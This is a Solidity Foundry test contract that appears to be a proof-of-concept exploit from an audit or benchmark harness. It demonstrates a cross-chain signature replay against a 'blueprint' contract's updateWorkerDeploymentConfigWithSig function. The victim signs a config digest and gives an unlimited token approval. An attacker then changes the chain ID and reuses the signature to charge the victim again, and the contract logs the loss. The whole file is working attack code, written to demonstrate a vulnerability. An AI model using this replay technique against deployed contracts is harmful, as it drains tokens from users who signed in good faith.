// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_391_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        address user = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);
        uint256 cost = 100e18;

        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), cost);

        string memory base64Proposal = "proposal";
        string memory serverURL = "server";

        vm.prank(user);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId, base64Proposal, address(0), serverURL, address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);

        string memory updatedConfig = "updated";
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, updatedConfig, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Capture a valid signature on the original chain.
        vm.prank(user);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, updatedConfig, sig
        );
        uint256 balBefore = mockToken.balanceOf(user);

        // Simulate replay on another chain with a different chain ID.
        vm.chainId(8453);
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(mockToken), projectId, requestID, updatedConfig, sig
            )
        );

        assertTrue(ok, "cross-chain replay failed");

        uint256 balAfter = mockToken.balanceOf(user);
        _impact("victim_loss", balBefore - balAfter);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
    }
}
